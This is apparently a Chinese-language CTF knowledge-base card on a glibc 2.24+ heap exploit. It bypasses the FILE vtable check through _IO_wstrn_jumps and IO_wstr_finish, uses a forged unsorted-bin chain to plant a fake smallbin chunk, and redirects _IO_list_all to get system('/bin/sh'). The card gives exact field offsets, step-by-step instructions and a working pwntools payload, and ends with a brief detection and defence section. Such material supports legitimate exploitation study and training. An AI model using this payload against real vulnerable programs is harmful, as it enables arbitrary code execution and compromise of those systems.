---
id: binary-pwn-heap-fsop-wstrn-jumps-wstr-finish-fake-smallbin
title: vtable 校验下 FSOP：unsorted 遍历塞入 0x60 假 smallbin 当 fake FILE，_IO_list_all=main_arena+88 后 _chain 落到 smallbin[4]，vtable=_IO_wstrn_jumps+0x10-0x18 调 IO_wstr_finish 经 [fp+0xe8]=system 拿 shell
type: scenario
domain: binary
path: binary/pwn/heap
technique: fsop-wstrn-jumps-wstr-finish-fake-smallbin-file
tags:
- pwn
- heap
- glibc
- fsop
- vtable-check
- io-wstrn-jumps
- io-wstr-finish
- unsorted-bin
- smallbin
- house-of-orange
- glibc-2.24
- glibc-2.26
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1464
  verified_at: '2026-12-21T09:04:57+08:00'
  notes: 已对照原文与图 03/04 核对：IO_validate_vtable 的 __start___libc_IO_vtables..__stop___libc_IO_vtables 区间校验(图 03)、_IO_wstrn_jumps+0x10 槽 IO_wstr_finish 伪代码与 [fp+0xe8] 间接调用、_wide_data=fp 复用、_IO_buf_base=/bin/sh、_IO_list_all=main_arena+88 后 _chain 落 smallbin[4]、伪造 unsorted 链(A->bk=fake_bin、fake_bin->size=0x61、fake_bin->bk=B)把 0x61 假块送进 smallbin[4](图 04)及 fake FILE 逐字段 payload 均与原文一致。dedup 复核：既有 binary-pwn-heap-fsop-io-wstr-jumps-double-chain-index 卡为 _IO_wstr_jumps/_IO_str_jumps-8→_IO_str_finish(_s._free_buffer)+_chain->_chain 二级索引(0xb0) 变体，本卡用的表(_IO_wstrn_jumps)、finish 函数(IO_wstr_finish 经 [fp+0xe8])与入口方式(伪造 unsorted 链塞 smallbin[4])均不同，--force 保留理由成立。未在本机复现。
url: /docs/binary/pwn/heap/binary-pwn-heap-fsop-wstrn-jumps-wstr-finish-fake-smallbin/
draft: false
kb_aliases:
- _IO_wstrn_jumps+0x10-0x18
- IO_wstr_finish
- io_validate_vtable 绕过
- 假 smallbin 0x60 fake FILE
- _IO_list_all=_chain smallbin
- house of orange 变体 libc 2.24
- 伪造 unsorted bin 链表塞 smallbin
---

## 一句话结论

libc 2.24 起 `IO_validate_vtable` 要求 vtable 指针落在 `__start___libc_IO_vtables`..`__stop___libc_IO_vtables` 段内，堆上假表失效；但可用段内的 `_IO_wstrn_jumps`：取 `vtable = _IO_wstrn_jumps + 0x10 - 0x18`（即 `_IO_wstrn_jumps - 8`），让 `_IO_OVERFLOW(fp, EOF)`（`(vtable+0x18)(fp, EOF)`）调到 +0x10 槽的 `IO_wstr_finish(fp, EOF)`；该函数会以 `fp->_wide_data->_IO_buf_base` 为参数调用 `[fp+0xe8]`。把 fake FILE 做成 0x60 的假 smallbin 块，靠 unsorted bin 遍历把它塞进 smallbin[4]；再 unsorted bin attack 令 `_IO_list_all = main_arena+88`，其 `_chain`（+0x68）正好读到 smallbin 槽 → 指向 fake_bin → 二次遍历触发上面的调用链 → `system("/bin/sh")`。

## 原理

- **vtable 校验**：原文贴出 `IO_validate_vtable(const struct _IO_jump_t *vtable)`：`section_length = __stop___libc_IO_vtables - __start___libc_IO_vtables; offset = vtable - __start___libc_IO_vtables; if (offset >= section_length) _IO_vtable_check();` —— 段外 vtable 会被 `_IO_vtable_check` 终止进程，所以要用段内已有的表。
- **段内目标表 `_IO_wstrn_jumps`**：其 +0x10 槽为 `IO_wstr_finish(fp, dummy)`：
  ```
  io_buf_base = fp->_wide_data->_IO_buf_base;
  if (io_buf_base && !(fp->_flags2 & 8))
      (fp[1].file._IO_read_ptr)(io_buf_base, dummy);   // call qword ptr [fp+0xE8]
  fp->_wide_data->_IO_buf_base = 0;
  _IO_wdefault_finish(fp, 0);
  ```
  把 `fp->_wide_data` 设成 `fp` 自身，`fp->_IO_buf_base` 设为 `/bin/sh` 的地址，`fp+0xe8` 设为 `system`，并令 `_flags2 & 8 == 0`、`_mode <= 0`、`_IO_write_ptr > _IO_write_base`，即可在 `_IO_OVERFLOW(fp, EOF)` 时执行 `system("/bin/sh")`。
- **fake FILE 如何进入 _IO_list_all 遍历**：unsorted bin attack 把 `_IO_list_all` 写成 `main_arena+88`——这个地址被当成 `_IO_FILE` 解释时，其 `_chain` 字段（+0x68）落在 main_arena 的 bin 槽区间，恰好是 smallbin 对应槽；只要 smallbin 槽里存的是我们伪造块的地址，遍历第二站就是 fake_bin。`_IO_flush_all_lockp` 对每个节点检查 `_mode <= 0 && _IO_write_ptr > _IO_write_base` 后调用 `_IO_OVERFLOW(fp, EOF)` = `(fp->vtable + 0x18)(fp, EOF)`。
- **怎么把 fake_bin 塞进 smallbin[4]**：原文针对"程序只能分配 0x310 的 chunk"的题目，伪造 unsorted bin 链表——free(A)、free(B) 后把 `A->bk` 改成 fake_bin 地址、`fake_bin->size = 0x61`、`fake_bin->bk = B`，使 unsorted 链表有 3 项（A → fake_bin → B）；第一次 `malloc(0x310)` 取走 A 后 fake_bin 成链表头；第二次 `malloc(0x310)` 遍历到 fake_bin 时因其 size 0x61 不满足请求，被放入 smallbin[4]（0x60 档），继续遍历后 B 被分配——于是 smallbin[4] 中保存了 fake_bin 的地址。
- **fake FILE 布局**（原文 payload，从 fake_bin chunk 起始地址起算，fp 与 chunk 头复用）：`_flags=0xfbad2084`、+0x8 `size=0x61`、+0x10 `0xb00bface`（fd）、+0x18 `B_addr`（bk，给 unsorted 遍历用）、+0x20 `_IO_write_base=0`、+0x28 `_IO_write_ptr=sh_addr`（须 > write_base）、+0x30 `wide_data->_IO_buf_base=sh_addr`、`_flags2=0`、`_wide_data=fake_bin`（复用自身）、`_mode=0`、vtable = `_IO_wstrn_jumps + 0x10 - 0x18`、`fp+0xe8 = system`。
- **触发**：`abort`（`malloc_printerr` 内部会调用）触发 `_IO_flush_all_lockp`，沿 `_IO_list_all` → `_chain` → fake_bin 遍历并 `_IO_OVERFLOW`，走到 `IO_wstr_finish` → `system("/bin/sh")`。

## 触发条件

- libc 2.24 及以后（存在 vtable 校验；原文指出这是对 House of Orange 在 libc 2.24 的再利用），且该版本仍存在 `IO_wstr_finish` 并可被 `_IO_wstrn_jumps` 段内表间接调用。
- 有 unsorted bin attack 能力（可改 unsorted 块 bk）与一次可控的 `abort`/`malloc_printerr` 触发。
- 能控制一块 0x60 假块（fake_bin）的内容并使其被插入 smallbin；在"只能分配 0x310 块"时可用伪造 unsorted 链表绕开限制。
- 已知 libc 基址（用于 sh_addr、system、`_IO_wstrn_jumps` 符号偏移）。

## 利用步骤

1. 分配 4 个 0x310 块（A X B K），`free(A)`、`free(B)`，A、B 进 unsorted bin 并由 bk 链接。
2. 改 `A->bk = fake_bin`（可控 0x60 块），写 `fake_bin->size = 0x61`、`fake_bin->bk = B`；unsorted 链表变为 3 项 A → fake_bin → B。
3. `malloc(0x310)`：取走 A，fake_bin 成链表头。
4. 再 `malloc(0x310)`：fake_bin 因 size 0x61 被分入 smallbin[4]，继续遍历取走 B；smallbin[4] 现在指向 fake_bin。
5. 按原文 payload 在 fake_bin 起始处摆 fake FILE（`_flags=0xfbad2084`、`size=0x61`、`bk=B_addr`、`_IO_write_base=0`、`_IO_write_ptr=sh_addr`、`wide_data->_IO_buf_base=sh_addr`、`_flags2=0`、`_wide_data=fake_bin`、`_mode=0`、`vtable=_IO_wstrn_jumps+0x10-0x18`、`fp+0xe8=system`）。
6. 用 unsorted bin attack 把 `_IO_list_all` 改为 `main_arena+88`。
7. 触发 abort（如错误 free 触发 malloc_printerr）→ `_IO_flush_all_lockp` → `_IO_list_all`(main_arena+88) 的 `_chain` 指向 smallbin[4] 的 fake_bin → `_IO_OVERFLOW` → `IO_wstr_finish` → `system("/bin/sh")`。

## PoC

```python
# 原文 fake_bin 内容（从 chunk 起始地址起算）
payload  = p64(0xfbad2084)                 # fp->_flags / fake FILE 起点
payload += p64(0x61)                       # chunk size 0x61（进 smallbin[4]）
payload += p64(0xb00bface)                 # fd（占位）
payload += p64(B_addr)                     # bk = B，供 unsorted 遍历链
payload += p64(0x0)                        # fp->_IO_write_base
payload += p64(libc_base + sh_addr)        # fp->_IO_write_ptr  (> write_base)
payload += p64(libc_base + sh_addr)        # fp->_wide_data->_IO_buf_base（= /bin/sh）
payload += b"A" * 60
payload += p64(0x0)                        # fp->_flags2（& 8 == 0）
payload += b"A" * 36
payload += p64(fake_bin)                   # fp->_wide_data = fake_bin（复用自身）
payload += b"A" * 24
payload += p64(0x0)                        # fp->_mode（<= 0）
payload += b"A" * 16
payload += p64(libc.symbols['_IO_wstrn_jumps'] + 0x10 - 0x18)  # fake vtable
payload += b"A" * 8
payload += p64(libc_base + libc.symbols['system'])             # fp+0xe8 -> system
```

```text
# 原文步骤（只能分配 0x310 的题）
A, X, B, K = alloc(0x310) x4
free(A); free(B)
A->bk = fake_bin ; fake_bin->size = 0x61 ; fake_bin->bk = B
alloc(0x310)            # 取 A
alloc(0x310)            # fake_bin 被分入 smallbin[4]，再取 B
# unsorted bin attack: _IO_list_all = main_arena + 88
# 触发 abort（malloc_printerr）-> _IO_flush_all_lockp
#   -> _chain(smallbin[4]) -> fake_bin -> _IO_OVERFLOW -> IO_wstr_finish -> system("/bin/sh")
```

## 变体与关联

- 同族主线：[[binary-pwn-heap-io-str-jumps-finish-free-buffer-system]]（`_IO_str_jumps-8` → `_IO_str_finish` → `_s._free_buffer=system`，glibc 2.24–2.27）；[[binary-pwn-heap-fsop-io-wstr-jumps-double-chain-index]]（`_IO_wstr_jumps` + `_chain->_chain` 两次索引变体）。
- 基础：House of Orange 的 unsorted bin attack 改 `_IO_list_all = main_arena+88` + `_IO_OVERFLOW`，见 [[binary-pwn-heap-house-of-orange-unsortedbin-io-list-all-fsop-system]]。
- 本卡的特有机制：`IO_wstr_finish` 间接调用 `[fp+0xe8](fp->_wide_data->_IO_buf_base)`（`_wide_data=fp`、`_IO_buf_base=/bin/sh`）；以及用伪造 unsorted 链表把 0x61 假块送进 smallbin[4]。
- 边界：偏移（`_IO_wstrn_jumps+0x10`、`+0xe8`、`_chain` 落在 smallbin[4]）取决于具体 libc 版本，需按题目 libc 重新核对。

## 检测与防御

- 检测：`_IO_list_all` 被写成 `main_arena+88`；smallbin 0x60 槽出现指向 0x60 假块（size=0x61 且内容为 FILE 形状）的节点；`fp->vtable` 为 `_IO_wstrn_jumps` 附近的错位值；`malloc_printerr`/abort 前出现异常 `_IO_flush_all_lockp` 调用。
- 防御：升级 glibc（2.28+ 移除 `_free_buffer` 类间接调用与 vtable 校验加严）；修复堆漏洞（UAF/溢出）；`full RELRO` + 随机化；监控 unsorted/Smallbin 链表完整性（glibc 的 `malloc(): corrupted ...` 打印）。
